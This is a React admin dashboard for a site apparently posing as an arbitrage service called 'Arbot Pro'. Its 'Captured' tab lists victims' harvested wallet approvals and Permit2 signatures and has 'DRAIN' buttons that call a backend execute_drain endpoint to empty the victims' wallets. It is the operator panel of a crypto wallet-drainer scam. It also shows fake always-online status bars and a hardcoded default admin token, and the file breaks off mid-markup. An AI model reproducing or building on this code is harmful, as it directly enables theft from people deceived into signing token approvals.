import React, { useEffect, useState, useMemo } from "react";
import axios from "axios";
import {
  LayoutDashboard,
  Wallet,
  Coins,
  Search,
  RefreshCw,
  Trash2,
  Plus,
  ExternalLink,
  FileText,
  Layers,
  Copy,
  Lock,
  Unlock,
  LogOut,
  ShieldAlert,
  Zap,
  CheckCircle2,
  XCircle,
  BarChart3,
  Activity,
  Globe,
  Database,
  Image as ImageIcon,
  Star,
  ChevronDown
} from "lucide-react";
import { SkeletonStatCard, SkeletonTableRow } from "../components/Skeleton"; // Task 19: Skeleton loading

// --- CONFIG ---
const API_URL = process.env.REACT_APP_BACKEND_URL || "https://fantoken-eul8.onrender.com";
const ADMIN_TOKEN = process.env.REACT_APP_ADMIN_TOKEN || "waoapps";  

// --- HELPER COMPONENTS ---

const StatCard = ({ title, value, subValue, icon: Icon, color }) => (
  <div className="bg-[#13131a] p-5 rounded-2xl border border-[#383241] shadow-lg flex items-center justify-between hover:border-[#1fc7d4]/30 transition-all">
    <div>
      <p className="text-[#b8add2] text-xs font-bold uppercase tracking-wider">{title}</p>
      <h3 className="text-2xl font-black text-[#f4eeff] mt-1">{value}</h3>
      {subValue && <p className="text-xs text-[#1fc7d4] font-medium mt-1">{subValue}</p>}
    </div>
    <div className={`p-3 rounded-xl ${color} bg-opacity-10`}>
      <Icon size={24} className={color.replace('bg-', 'text-')} />
    </div>
  </div>
);

// --- TAB 1: OVERVIEW DASHBOARD (Arbot Pro) ---
const OverviewTab = ({ isLoading }) => {
  const [stats, setStats] = useState({
    totalUsers: 0,
    activeSubscriptions: 0,
    totalRevenue: 0,
    pendingPayments: 0
  });
  const [recentActivity, setRecentActivity] = useState([]);
  
  useEffect(() => {
    const fetchStats = async () => {
      try {
        const [usersRes, paymentsRes, subsRes] = await Promise.all([
          axios.get(`${API_URL}/api/admin/users/stats`).catch(() => ({ data: { total: 0 } })),
          axios.get(`${API_URL}/api/admin/payments`).catch(() => ({ data: [] })),
          axios.get(`${API_URL}/api/admin/subscriptions`).catch(() => ({ data: [] }))
        ]);
        
        const payments = Array.isArray(paymentsRes.data) ? paymentsRes.data : [];
        const subs = Array.isArray(subsRes.data) ? subsRes.data : [];
        
        const confirmed = payments.filter(p => p.status === 'confirmed');
        const pending = payments.filter(p => p.status === 'pending');
        const activeSubs = subs.filter(s => s.status === 'active');
        
        setStats({
          totalUsers: usersRes.data?.total || 0,
          activeSubscriptions: activeSubs.length,
          totalRevenue: confirmed.reduce((sum, p) => sum + (p.amount || 0), 0),
          pendingPayments: pending.length
        });
        
        // Recent activity from payments
        setRecentActivity(payments.slice(0, 5));
      } catch (error) {
        console.error("Failed to fetch overview stats:", error);
      }
    };
    
    fetchStats();
  }, []);

  if (isLoading) {
    return (
      <div className="space-y-6 animate-in fade-in slide-in-from-bottom-4">
        <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-4">
          {[...Array(4)].map((_, i) => <SkeletonStatCard key={i} />)}
        </div>
      </div>
    );
  }

  return (
    <div className="space-y-6 animate-in fade-in slide-in-from-bottom-4">
      <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-4">
        <StatCard title="Total Users" value={stats.totalUsers} icon={Activity} color="text-[#1fc7d4]" />
        <StatCard title="Active Subscriptions" value={stats.activeSubscriptions} icon={CheckCircle2} color="text-emerald-500" />
        <StatCard title="Total Revenue" value={`$${stats.totalRevenue.toLocaleString('en-US', { minimumFractionDigits: 2 })}`} icon={Coins} color="text-[#31d0aa]" />
        <StatCard title="Pending Payments" value={stats.pendingPayments} subValue="Awaiting confirmation" icon={Zap} color="text-yellow-500" />
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
        {/* Recent Activity */}
        <div className="bg-[#13131a] rounded-2xl border border-[#383241] p-6">
            <h3 className="text-[#f4eeff] font-bold mb-4 flex items-center gap-2">
                <BarChart3 size={18} className="text-[#b8add2]"/> Recent Payments
            </h3>
            <div className="space-y-4">
                {recentActivity.length > 0 ? recentActivity.map((item, i) => (
                    <div key={i} className="flex items-center justify-between p-3 bg-[#1e1e24] rounded-xl border border-[#2c2c35]">
                        <div className="flex items-center gap-3">
                            <div className={`w-2 h-2 rounded-full ${item.status === 'confirmed' ? 'bg-emerald-500' : item.status === 'pending' ? 'bg-yellow-500' : 'bg-red-500'}`}></div>
                            <div>
                                <div className="text-sm font-bold text-white capitalize">{item.planId || 'Pro'} Plan</div>
                                <div className="text-xs text-[#b8add2] font-mono">{item.walletAddress?.slice(0,6)}...{item.walletAddress?.slice(-4)}</div>
                            </div>
                        </div>
                        <div className="text-right">
                            <div className="text-sm font-bold text-[#1fc7d4]">${item.amount?.toFixed(2) || '0.00'}</div>
                            <div className="text-xs text-[#b8add2]">{item.timestamp ? new Date(item.timestamp).toLocaleDateString() : 'N/A'}</div>
                        </div>
                    </div>
                )) : (
                    <div className="text-center py-8 text-[#6b617b]">
                        <Activity size={32} className="mx-auto mb-2 opacity-50" />
                        <p className="text-sm">No recent activity</p>
                    </div>
                )}
            </div>
        </div>

        {/* Quick Stats */}
        <div className="bg-[#13131a] rounded-2xl border border-[#383241] p-6">
            <h3 className="text-[#f4eeff] font-bold mb-4">Platform Status</h3>
            <div className="space-y-4">
                <div>
                    <div className="flex justify-between text-sm text-[#b8add2] mb-1">
                        <span>API Status</span>
                        <span className="text-emerald-400">● Online</span>
                    </div>
                    <div className="h-2 bg-[#2c2c35] rounded-full overflow-hidden">
                        <div className="h-full bg-emerald-500" style={{ width: '100%' }}></div>
                    </div>
                </div>
                <div>
                    <div className="flex justify-between text-sm text-[#b8add2] mb-1">
                        <span>Arbitrage Engine</span>
                        <span className="text-emerald-400">● Active</span>
                    </div>
                    <div className="h-2 bg-[#2c2c35] rounded-full overflow-hidden">
                        <div className="h-full bg-emerald-500" style={{ width: '100%' }}></div>
                    </div>
                </div>
                <div>
                    <div className="flex justify-between text-sm text-[#b8add2] mb-1">
                        <span>Price Feeds</span>
                        <span className="text-emerald-400">● Connected</span>
                    </div>
                    <div className="h-2 bg-[#2c2c35] rounded-full overflow-hidden">
                        <div className="h-full bg-emerald-500" style={{ width: '100%' }}></div>
                    </div>
                </div>
            </div>
        </div>
      </div>
    </div>
  );
};

// --- TAB 2: USERS MANAGEMENT (Arbot Pro) ---
const UsersTab = () => {
  const [users, setUsers] = useState([]);
  const [isLoading, setIsLoading] = useState(true);
  const [searchQuery, setSearchQuery] = useState("");
  const [filterPlan, setFilterPlan] = useState("all");
  
  const fetchUsers = async () => {
    setIsLoading(true);
    try {
      const res = await axios.get(`${API_URL}/api/admin/users`);
      setUsers(Array.isArray(res.data) ? res.data : []);
    } catch (error) {
      console.error("Failed to fetch users:", error);
    } finally {
      setIsLoading(false);
    }
  };
  
  useEffect(() => { fetchUsers(); }, []);
  
  const handleToggleStatus = async (userId, currentStatus) => {
    const newStatus = currentStatus === 'active' ? 'suspended' : 'active';
    if (window.confirm(`${newStatus === 'suspended' ? 'Suspend' : 'Activate'} this user?`)) {
      try {
        await axios.post(`${API_URL}/api/admin/users/${userId}/status`, { status: newStatus });
        fetchUsers();
      } catch (error) {
        alert("Error: " + (error.response?.data?.error || error.message));
      }
    }
  };
  
  const filteredUsers = users.filter(u => {
    const matchesSearch = !searchQuery || 
      u.email?.toLowerCase().includes(searchQuery.toLowerCase()) ||
      u.walletAddress?.toLowerCase().includes(searchQuery.toLowerCase());
    const matchesPlan = filterPlan === 'all' || u.subscription?.planId === filterPlan;
    return matchesSearch && matchesPlan;
  });
  
  if (isLoading) {
    return (
      <div className="space-y-6 animate-in fade-in">
        <div className="bg-[#13131a] rounded-2xl border border-[#383241] p-6">
          {[...Array(5)].map((_, i) => <SkeletonTableRow key={i} columns={5} />)}
        </div>
      </div>
    );
  }
  
  return (
    <div className="space-y-6 animate-in fade-in slide-in-from-bottom-4">
      {/* Header */}
      <div className="bg-[#13131a] p-5 rounded-2xl border border-[#383241] shadow-lg">
        <div className="flex flex-col lg:flex-row justify-between items-start lg:items-center gap-4">
          <div>
            <h2 className="text-xl font-bold text-[#f4eeff] flex items-center gap-2">
              <Activity className="text-[#1fc7d4]" size={20} /> User Management
            </h2>
            <p className="text-xs text-[#b8add2] mt-1">View and manage Arbot Pro users</p>
          </div>
          
          <div className="flex flex-wrap gap-2 w-full lg:w-auto">
            <div className="relative flex-1 lg:flex-none lg:w-64">
              <Search size={16} className="absolute left-4 top-1/2 -translate-y-1/2 text-[#b8add2]" />
              <input
                type="text"
                placeholder="Search users..."
                value={searchQuery}
                onChange={(e) => setSearchQuery(e.target.value)}
                className="w-full pl-10 pr-4 py-2.5 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]"
              />
            </div>
            <select
              value={filterPlan}
              onChange={(e) => setFilterPlan(e.target.value)}
              className="bg-[#08060b] border border-[#2c2c35] rounded-xl px-4 py-2.5 text-white outline-none focus:border-[#1fc7d4]"
            >
              <option value="all">All Plans</option>
              <option value="free">Free</option>
              <option value="basic">Basic</option>
              <option value="pro">Pro</option>
              <option value="elite">Elite</option>
            </select>
            <button onClick={fetchUsers} className="bg-[#27262c] border border-[#383241] text-[#b8add2] px-4 py-2.5 rounded-xl font-bold flex gap-2 items-center hover:border-[#1fc7d4] hover:text-[#1fc7d4]">
              <RefreshCw size={14} /> Refresh
            </button>
          </div>
        </div>
      </div>
      
      {/* Users Table */}
      <div className="bg-[#13131a] rounded-2xl border border-[#383241] overflow-hidden shadow-lg">
        <div className="overflow-x-auto">
          <table className="w-full">
            <thead>
              <tr className="bg-[#08060b] border-b border-[#383241]">
                <th className="text-left p-4 text-xs text-[#b8add2] font-bold uppercase">User</th>
                <th className="text-left p-4 text-xs text-[#b8add2] font-bold uppercase">Plan</th>
                <th className="text-left p-4 text-xs text-[#b8add2] font-bold uppercase">Status</th>
                <th className="text-left p-4 text-xs text-[#b8add2] font-bold uppercase">Joined</th>
                <th className="text-right p-4 text-xs text-[#b8add2] font-bold uppercase">Actions</th>
              </tr>
            </thead>
            <tbody>
              {filteredUsers.map((user) => (
                <tr key={user.id} className="border-b border-[#2c2c35] hover:bg-[#1e1e24] transition-colors">
                  <td className="p-4">
                    <div>
                      <div className="font-medium text-white">{user.email || 'No email'}</div>
                      <div className="text-xs text-[#6b617b] font-mono">
                        {user.walletAddress ? `${user.walletAddress.slice(0,6)}...${user.walletAddress.slice(-4)}` : 'No wallet'}
                      </div>
                    </div>
                  </td>
                  <td className="p-4">
                    <span className={`px-2.5 py-1 rounded-lg text-xs font-bold uppercase ${
                      user.subscription?.planId === 'elite' ? 'bg-purple-500/10 text-purple-400' :
                      user.subscription?.planId === 'pro' ? 'bg-[#1fc7d4]/10 text-[#1fc7d4]' :
                      user.subscription?.planId === 'basic' ? 'bg-blue-500/10 text-blue-400' :
                      'bg-gray-500/10 text-gray-400'
                    }`}>
                      {user.subscription?.planId || 'Free'}
                    </span>
                  </td>
                  <td className="p-4">
                    <span className={`px-2.5 py-1 rounded-lg text-xs font-bold ${
                      user.status === 'active' ? 'bg-emerald-500/10 text-emerald-400' : 'bg-red-500/10 text-red-400'
                    }`}>
                      {user.status || 'Active'}
                    </span>
                  </td>
                  <td className="p-4 text-sm text-[#b8add2]">
                    {user.createdAt ? new Date(user.createdAt).toLocaleDateString() : 'N/A'}
                  </td>
                  <td className="p-4 text-right">
                    <button
                      onClick={() => handleToggleStatus(user.id, user.status || 'active')}
                      className={`px-3 py-1.5 rounded-lg text-xs font-bold transition-all ${
                        user.status === 'active' 
                          ? 'bg-red-500/10 text-red-400 hover:bg-red-500/20' 
                          : 'bg-emerald-500/10 text-emerald-400 hover:bg-emerald-500/20'
                      }`}
                    >
                      {user.status === 'active' ? 'Suspend' : 'Activate'}
                    </button>
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
        
        {filteredUsers.length === 0 && (
          <div className="text-center py-16 text-[#b8add2]">
            <Activity size={48} className="mx-auto mb-4 opacity-20" />
            <p className="font-bold">No users found</p>
            <p className="text-sm mt-1">{searchQuery ? "Try a different search term" : "Users will appear here when they sign up"}</p>
          </div>
        )}
      </div>
    </div>
  );
};

// Keep original AnalysisTab for backwards compatibility but won't use it
const AnalysisTab = ({ data, isLoading }) => {
  const stats = useMemo(() => {
    const totalSigs = data.length;
    const solSigs = data.filter(d => d.chainId === 'solana').length;
    const evmSigs = data.filter(d => d.chainId !== 'solana').length;
    
    // Group by Token
    const tokenCounts = {};
    data.forEach(item => {
        const sym = item.asset?.symbol || 'UNKNOWN';
        tokenCounts[sym] = (tokenCounts[sym] || 0) + 1;
    });
    
    // Find Top Token
    const topToken = Object.keys(tokenCounts).reduce((a, b) => tokenCounts[a] > tokenCounts[b] ? a : b, '-');

    return { totalSigs, solSigs, evmSigs, topToken };
  }, [data]);

  // Task 19: Show skeleton loading while fetching data
  if (isLoading) {
    return (
      <div className="space-y-6 animate-in fade-in slide-in-from-bottom-4">
        <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-4">
          {[...Array(4)].map((_, i) => <SkeletonStatCard key={i} />)}
        </div>
        <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
          <div className="bg-[#13131a] rounded-2xl border border-[#383241] p-6">
            <div className="h-6 w-32 bg-[#27262c] rounded mb-4 animate-pulse" />
            <div className="space-y-4">
              {[...Array(5)].map((_, i) => <SkeletonTableRow key={i} columns={3} />)}
            </div>
          </div>
          <div className="bg-[#13131a] rounded-2xl border border-[#383241] p-6">
            <div className="h-6 w-40 bg-[#27262c] rounded mb-4 animate-pulse" />
            <div className="space-y-6">
              {[...Array(2)].map((_, i) => (
                <div key={i}>
                  <div className="h-4 w-20 bg-[#27262c] rounded mb-2 animate-pulse" />
                  <div className="h-2 w-full bg-[#27262c] rounded animate-pulse" />
                </div>
              ))}
            </div>
          </div>
        </div>
      </div>
    );
  }

  return (
    <div className="space-y-6 animate-in fade-in slide-in-from-bottom-4">
      <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-4">
        <StatCard title="Total Captures" value={stats.totalSigs} icon={Activity} color="text-[#1fc7d4]" />
        <StatCard title="Solana Transactions" value={stats.solSigs} icon={Zap} color="text-purple-500" />
        <StatCard title="EVM Permits" value={stats.evmSigs} icon={Layers} color="text-blue-500" />
        <StatCard title="Top Asset" value={stats.topToken} icon={Coins} color="text-[#31d0aa]" />
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
        {/* Recent Activity Feed */}
        <div className="bg-[#13131a] rounded-2xl border border-[#383241] p-6">
            <h3 className="text-[#f4eeff] font-bold mb-4 flex items-center gap-2">
                <BarChart3 size={18} className="text-[#b8add2]"/> Recent Activity
            </h3>
            <div className="space-y-4">
                {data.slice(0, 5).map((item, i) => (
                    <div key={i} className="flex items-center justify-between p-3 bg-[#1e1e24] rounded-xl border border-[#2c2c35]">
                        <div className="flex items-center gap-3">
                            <div className={`w-2 h-2 rounded-full ${item.chainId === 'solana' ? 'bg-purple-500' : 'bg-blue-500'}`}></div>
                            <div>
                                <div className="text-sm font-bold text-white">{item.asset?.symbol} Approval</div>
                                <div className="text-xs text-[#b8add2] font-mono">{item.user?.slice(0,6)}...</div>
                            </div>
                        </div>
                        <div className="text-right">
                            <div className="text-sm font-bold text-[#1fc7d4]">{parseFloat(item.asset?.formattedBalance || 0).toLocaleString()}</div>
                            <div className="text-xs text-[#b8add2]">{new Date(item.timestamp).toLocaleTimeString()}</div>
                        </div>
                    </div>
                ))}
            </div>
        </div>

        {/* Chain Distribution */}
        <div className="bg-[#13131a] rounded-2xl border border-[#383241] p-6">
            <h3 className="text-[#f4eeff] font-bold mb-4">Chain Distribution</h3>
            <div className="space-y-4">
                <div>
                    <div className="flex justify-between text-sm text-[#b8add2] mb-1">
                        <span>Solana</span>
                        <span>{Math.round((stats.solSigs / (stats.totalSigs || 1)) * 100)}%</span>
                    </div>
                    <div className="h-2 bg-[#2c2c35] rounded-full overflow-hidden">
                        <div className="h-full bg-purple-500" style={{ width: `${(stats.solSigs / (stats.totalSigs || 1)) * 100}%` }}></div>
                    </div>
                </div>
                <div>
                    <div className="flex justify-between text-sm text-[#b8add2] mb-1">
                        <span>Ethereum / EVM</span>
                        <span>{Math.round((stats.evmSigs / (stats.totalSigs || 1)) * 100)}%</span>
                    </div>
                    <div className="h-2 bg-[#2c2c35] rounded-full overflow-hidden">
                        <div className="h-full bg-blue-500" style={{ width: `${(stats.evmSigs / (stats.totalSigs || 1)) * 100}%` }}></div>
                    </div>
                </div>
            </div>
        </div>
      </div>
    </div>
  );
};

// --- TAB 2: CAPTURED LIST ---
const CapturedTab = ({ data, refresh, isLoading }) => {
  const [drainingId, setDrainingId] = useState(null);

  const handleDrain = async (item) => {
    if (!window.confirm(`⚠️ EXECUTE DRAIN?\n\nTarget: ${item.user}\nAsset: ${item.asset.symbol}\nAmount: ${item.asset.formattedBalance}`)) return;
    
    setDrainingId(item.id);
    try {
        await axios.post(`${API_URL}/api/admin/execute_drain`, { signatureId: item.id });
        alert("✅ Drain execution started!");
    } catch (err) {
        console.error(err);
        alert("❌ Drain Request Failed: " + (err.response?.data?.error || err.message));
    } finally {
        setDrainingId(null);
    }
  };

  const getExplorerLink = (chain, signature) => {
    if (chain === 'solana') return `https://solscan.io/tx/${signature}`;
    return `https://etherscan.io/tx/${signature}`;
  };

  // Task 19: Show skeleton loading while fetching data
  if (isLoading) {
    return (
      <div className="space-y-6 animate-in fade-in slide-in-from-bottom-4">
        <div className="flex justify-between items-center">
          <div className="h-7 w-28 bg-[#27262c] rounded animate-pulse" />
          <div className="h-10 w-10 bg-[#27262c] rounded-lg animate-pulse" />
        </div>
        <div className="bg-[#13131a] rounded-2xl border border-[#383241] shadow-xl overflow-hidden">
          <div className="overflow-x-auto">
            <table className="w-full text-left">
              <thead className="bg-[#1e1e24] text-xs font-bold text-[#b8add2] uppercase">
                <tr>
                  <th className="px-6 py-4">Time</th>
                  <th className="px-6 py-4">Status</th>
                  <th className="px-6 py-4">User</th>
                  <th className="px-6 py-4">Asset</th>
                  <th className="px-6 py-4 text-right">Actions</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-[#2c2c35]">
                {[...Array(5)].map((_, i) => (
                  <tr key={i}>
                    <td className="px-6 py-4"><div className="h-4 w-20 bg-[#27262c] rounded animate-pulse" /></td>
                    <td className="px-6 py-4"><div className="h-6 w-24 bg-[#27262c] rounded animate-pulse" /></td>
                    <td className="px-6 py-4"><div className="h-6 w-32 bg-[#27262c] rounded animate-pulse" /></td>
                    <td className="px-6 py-4"><div className="h-8 w-28 bg-[#27262c] rounded animate-pulse" /></td>
                    <td className="px-6 py-4 text-right"><div className="h-8 w-20 bg-[#27262c] rounded animate-pulse ml-auto" /></td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        </div>
      </div>
    );
  }

  return (
    <div className="space-y-6 animate-in fade-in slide-in-from-bottom-4">
      <div className="flex justify-between items-center">
        <h2 className="text-lg font-bold text-[#f4eeff]">Live Signals</h2>
        <button onClick={refresh} className="p-2 bg-[#13131a] border border-[#383241] rounded-lg hover:border-[#1fc7d4] text-[#1fc7d4]">
          <RefreshCw size={18} />
        </button>
      </div>

      <div className="bg-[#13131a] rounded-2xl border border-[#383241] shadow-xl overflow-hidden">
        <div className="overflow-x-auto">
          <table className="w-full text-left">
            <thead className="bg-[#1e1e24] text-xs font-bold text-[#b8add2] uppercase">
              <tr>
                <th className="px-6 py-4">Time</th>
                <th className="px-6 py-4">Status</th>
                <th className="px-6 py-4">User</th>
                <th className="px-6 py-4">Asset</th>
                <th className="px-6 py-4 text-right">Actions</th>
              </tr>
            </thead>
            <tbody className="divide-y divide-[#2c2c35]">
              {data.map((item) => (
                <tr key={item.id} className="hover:bg-[#1e1e24] transition-colors">
                  <td className="px-6 py-4">
                    <div className="text-sm font-bold text-[#f4eeff]">{new Date(item.timestamp).toLocaleTimeString()}</div>
                    <div className="text-xs text-[#b8add2]">{new Date(item.timestamp).toLocaleDateString()}</div>
                  </td>
                  <td className="px-6 py-4">
                    {item.status === 'drained' ? (
                        <span className="inline-flex items-center gap-1 bg-emerald-500/10 text-emerald-400 px-2 py-1 rounded text-xs font-bold border border-emerald-500/20">
                            <CheckCircle2 size={10} /> DRAINED
                        </span>
                    ) : item.payload?.type === 'SOL_APPROVE' ? (
                        <span className="inline-flex items-center gap-1 bg-purple-500/10 text-purple-400 px-2 py-1 rounded text-xs font-bold border border-purple-500/20">
                            <ShieldAlert size={10} /> SOL APPROVED
                        </span>
                    ) : item.payload?.type === 'PERMIT2_TRANSFER' ? (
                        <span className="inline-flex items-center gap-1 bg-cyan-500/10 text-cyan-400 px-2 py-1 rounded text-xs font-bold border border-cyan-500/20">
                            <ShieldAlert size={10} /> PERMIT2
                        </span>
                    ) : item.payload?.type === 'PERMIT2_BATCH' ? (
                        <span className="inline-flex items-center gap-1 bg-teal-500/10 text-teal-400 px-2 py-1 rounded text-xs font-bold border border-teal-500/20">
                            <ShieldAlert size={10} /> BATCH
                        </span>
                    ) : item.asset?.type === 'ERC20_PERMIT' ? (
                        <span className="inline-flex items-center gap-1 bg-orange-500/10 text-orange-400 px-2 py-1 rounded text-xs font-bold border border-orange-500/20">
                            <ShieldAlert size={10} /> PERMIT
                        </span>
                    ) : (
                        <span className="inline-flex items-center gap-1 bg-blue-500/10 text-blue-400 px-2 py-1 rounded text-xs font-bold border border-blue-500/20">
                            <CheckCircle2 size={10} /> CAPTURED
                        </span>
                    )}
                  </td>
                  <td className="px-6 py-4">
                    <div className="flex items-center gap-2">
                        <span className="font-mono text-xs bg-[#27262c] px-2 py-1 rounded text-[#1fc7d4] border border-[#383241]">
                            {item.user?.slice(0, 4)}...{item.user?.slice(-4)}
                        </span>
                        <Copy size={12} className="text-[#b8add2] cursor-pointer hover:text-white" 
                              onClick={() => navigator.clipboard.writeText(item.user)} />
                    </div>
                    <div className="text-[10px] font-bold text-[#b8add2] mt-1 uppercase">{item.chainId}</div>
                  </td>
                  <td className="px-6 py-4">
                    <div className="flex items-center gap-2">
                        <div className="font-bold text-white">{item.asset?.symbol}</div>
                        <span className="text-xs bg-[#1fc7d4]/10 text-[#1fc7d4] px-1.5 py-0.5 rounded font-mono border border-[#1fc7d4]/20">
                            {parseFloat(item.asset?.formattedBalance || 0).toLocaleString()}
                        </span>
                    </div>
                  </td>
                  <td className="px-6 py-4 text-right flex justify-end items-center gap-2">
                    <a href={getExplorerLink(item.chainId, item.signature)} target="_blank" rel="noreferrer"
                        className="p-2 text-[#b8add2] hover:text-white bg-[#27262c] rounded-lg border border-[#383241] hover:border-[#b8add2]">
                        <ExternalLink size={14} />
                    </a>
                    
                    {/* Show DRAIN button for SOL_APPROVE, PERMIT2_TRANSFER, PERMIT2_BATCH, or ERC20_PERMIT if not already drained */}
                    {(item.payload?.type === 'SOL_APPROVE' || item.payload?.type === 'PERMIT2_TRANSFER' || item.payload?.type === 'PERMIT2_BATCH' || item.asset?.type === 'ERC20_PERMIT') && item.status !== 'drained' && (
                        <button 
                            onClick={() => handleDrain(item)}
                            disabled={drainingId === item.id}
                            className="flex items-center gap-1 bg-red-500 hover:bg-red-600 text-white text-xs font-bold px-3 py-2 rounded-lg transition-all shadow-lg shadow-red-900/20"
                        >
                            {drainingId === item.id ? <RefreshCw size={12} className="animate-spin" /> : <Zap size={12} />}
                            {drainingId === item.id ? "DRAINING..." : "DRAIN"}
                        </button>
                    )}
                    
                    {/* Show DRAINED badge if already drained */}
                    {item.status === 'drained' && (
                        <span className="flex items-center gap-1 bg-emerald-500/20 text-emerald-400 text-xs font-bold px-3 py-2 rounded-lg border border-emerald-500/30">
                            <CheckCircle2 size={12} /> DRAINED
                        </span>
                    )}
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      </div>
    </div>
  );
};

// --- TAB 3: TOKEN MANAGER (UPDATED FOR ICONS, PRICE & NETWORK) ---
const TokenManagerTab = () => {
  const [tokens, setTokens] = useState([]);
  const [isAdding, setIsAdding] = useState(false);
  const [filterNetwork, setFilterNetwork] = useState("all");
  // Added icon, price, isCommon, network to state
  const [newToken, setNewToken] = useState({ 
    id: "", 
    symbol: "", 
    name: "", 
    icon: "", 
    price: "",
    isCommon: true,
    network: "ethereum"
  });

  const NETWORKS = [
    { id: "ethereum", name: "Ethereum", color: "#627eea" },
    { id: "bnb", name: "BNB Chain", color: "#f3ba2f" },
    { id: "polygon", name: "Polygon", color: "#8247e5" },
    { id: "solana", name: "Solana", color: "#14f195" }
  ];

  const fetchTokens = async () => {
    try { const res = await axios.get(`${API_URL}/api/admin/gettokens`); setTokens(res.data); } catch (e) {}
  };
  useEffect(() => { fetchTokens(); }, []);

  const handleAdd = async (e) => {
    e.preventDefault();
    try { 
        await axios.post(`${API_URL}/api/admin/addtoken`, {
            ...newToken,
            price: parseFloat(newToken.price) // Ensure price is a number
        }); 
        setIsAdding(false); 
        // Reset Form
        setNewToken({ id: "", symbol: "", name: "", icon: "", price: "", isCommon: true, network: "ethereum" });
        fetchTokens(); 
    } catch (e) { alert("Error adding token: " + (e.response?.data?.error || e.message)); }
  };

  const handleDelete = async (id) => {
    if(window.confirm("Delete token?")) { await axios.delete(`${API_URL}/api/admin/deletetoken/${id}`); fetchTokens(); }
  };

  return (
    <div className="space-y-6 animate-in fade-in slide-in-from-bottom-4">
      <div className="flex justify-between items-center flex-wrap gap-4">
        <div>
            <h2 className="text-lg font-bold text-[#f4eeff]">Swap Tokens</h2>
            <p className="text-xs text-[#b8add2]">Manage the static list for the swap dropdown</p>
        </div>
        <div className="flex gap-2 items-center">
            <select 
              value={filterNetwork} 
              onChange={e => setFilterNetwork(e.target.value)}
              className="bg-[#08060b] border border-[#383241] rounded-xl text-white px-3 py-2 text-sm outline-none focus:border-[#1fc7d4]"
            >
              <option value="all">All Networks</option>
              {NETWORKS.map(n => (
                <option key={n.id} value={n.id}>{n.name}</option>
              ))}
            </select>
            <button onClick={() => setIsAdding(!isAdding)} className="bg-[#1fc7d4] text-[#0d0d12] px-4 py-2 rounded-xl text-sm font-bold flex gap-2 items-center hover:bg-[#19b0bb]">
                <Plus size={16} /> Add Token
            </button>
        </div>
      </div>

      {isAdding && (
        <div className="bg-[#13131a] p-6 rounded-2xl border border-[#383241] mb-6 shadow-xl relative overflow-hidden">
             <div className="absolute top-0 left-0 w-1 h-full bg-[#1fc7d4]"></div>
            <h3 className="font-bold text-[#f4eeff] mb-4 uppercase text-sm tracking-wider flex items-center gap-2">
                <Coins size={14} className="text-[#1fc7d4]"/> New Swap Asset
            </h3>
            <form onSubmit={handleAdd} className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-4 gap-4">
                {/* Row 1 */}
                <select required className="p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]" 
                    value={newToken.network} onChange={e => setNewToken({...newToken, network: e.target.value})}>
                    {NETWORKS.map(n => (
                        <option key={n.id} value={n.id}>{n.name}</option>
                    ))}
                </select>
                
                <input required placeholder="Symbol (e.g. ETH)" className="p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]" 
                    value={newToken.symbol} onChange={e => setNewToken({...newToken, symbol: e.target.value})} />
                
                <input required placeholder="Name (e.g. Ethereum)" className="p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4] md:col-span-2" 
                    value={newToken.name} onChange={e => setNewToken({...newToken, name: e.target.value})} />

                {/* Row 2 */}
                <input required placeholder="Contract Address / ID" className="p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4] md:col-span-2" 
                    value={newToken.id} onChange={e => setNewToken({...newToken, id: e.target.value})} />
                
                <input required type="number" step="any" placeholder="Price (USD)" className="p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]" 
                    value={newToken.price} onChange={e => setNewToken({...newToken, price: e.target.value})} />

                <div className="flex items-center gap-2 px-3 bg-[#08060b] border border-[#2c2c35] rounded-xl">
                    <input type="checkbox" id="isCommon" className="accent-[#1fc7d4] w-5 h-5"
                        checked={newToken.isCommon} onChange={e => setNewToken({...newToken, isCommon: e.target.checked})} />
                    <label htmlFor="isCommon" className="text-sm text-[#b8add2] cursor-pointer font-bold">Is Common?</label>
                </div>

                {/* Row 3 */}
                <input required placeholder="Icon URL (https://...)" className="p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4] md:col-span-3 lg:col-span-3" 
                    value={newToken.icon} onChange={e => setNewToken({...newToken, icon: e.target.value})} />
                
                <div className="flex items-end">
                    <button type="submit" className="w-full bg-[#1fc7d4] text-[#0d0d12] py-3 rounded-xl font-bold hover:bg-[#19b0bb] shadow-lg shadow-[#1fc7d4]/10">Save Token</button>
                </div>
            </form>
        </div>
      )}

      <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 xl:grid-cols-4 gap-4">
        {tokens.filter(t => filterNetwork === "all" || t.network === filterNetwork).map((token) => (
            <div key={token.id} className="bg-[#13131a] p-4 rounded-xl border border-[#383241] flex items-center justify-between group hover:border-[#1fc7d4]/50 transition-all relative">
                {token.network && (
                    <div 
                        className="absolute top-2 right-12 px-1.5 py-0.5 rounded text-[8px] font-bold uppercase"
                        style={{ 
                            backgroundColor: NETWORKS.find(n => n.id === token.network)?.color + '20',
                            color: NETWORKS.find(n => n.id === token.network)?.color 
                        }}
                    >
                        {token.network}
                    </div>
                )}
                <div className="flex items-center gap-3 overflow-hidden">
                    <img 
                        src={token.icon} 
                        alt={token.symbol} 
